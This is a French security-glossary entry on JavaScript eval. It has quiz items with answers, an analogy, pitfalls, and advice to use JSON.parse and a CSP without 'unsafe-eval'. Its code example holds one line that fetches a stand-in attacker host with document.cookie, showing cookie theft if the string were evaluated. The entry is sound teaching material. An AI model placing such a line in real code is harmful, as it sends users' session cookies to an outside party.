---
mot: EVAL
titre: eval
niveau: 3
voir_aussi: [INNERHTML, NONCE, SAST]
docs:
  - titre: MDN – eval() (ne jamais utiliser eval !)
    url: https://developer.mozilla.org/fr/docs/Web/JavaScript/Reference/Global_Objects/eval
defis:
  - affirmation: "Passer une chaîne à setTimeout est plus sûr qu'eval."
    reponse: faux
    explication: "setTimeout(\"…\") exécute aussi la chaîne comme du code."
    phrase: "Passer une chaîne à `setTimeout`, `setInterval` ou `new Function` : c'est un eval déguisé."
  - affirmation: "JSON.parse lit des données sans exécuter de code."
    reponse: vrai
    explication: "Contrairement à eval."
    phrase: "JSON.parse pour les données."
---

## Définition

**eval** exécute une **chaîne de caractères comme du code** (en JavaScript, Python…). Si cette chaîne contient, même en partie, une donnée de l'utilisateur, celui-ci peut faire exécuter ce qu'il veut. On ne s'en sert pratiquement jamais.

## Analogie

Lire à voix haute, comme un ordre, n'importe quel papier glissé sous ta porte.

## En pratique

```javascript
const saisie = "2 + 2; fetch('https://pirate.exemple/?c=' + document.cookie)";
// eval(saisie) exécuterait aussi le vol de cookie
const donnees = JSON.parse('{"total": 4}'); // pour des données : JSON.parse, jamais eval
console.log(saisie.length, donnees.total);
```

## Pièges courants

- Passer une chaîne à `setTimeout`, `setInterval` ou `new Function` : c'est un eval déguisé.
- L'utiliser pour lire du JSON : `JSON.parse` le fait sans exécuter de code.

## À retenir

- Exécute une chaîne comme du code.
- JSON.parse pour les données.
- Une CSP sans `'unsafe-eval'` l'interdit.
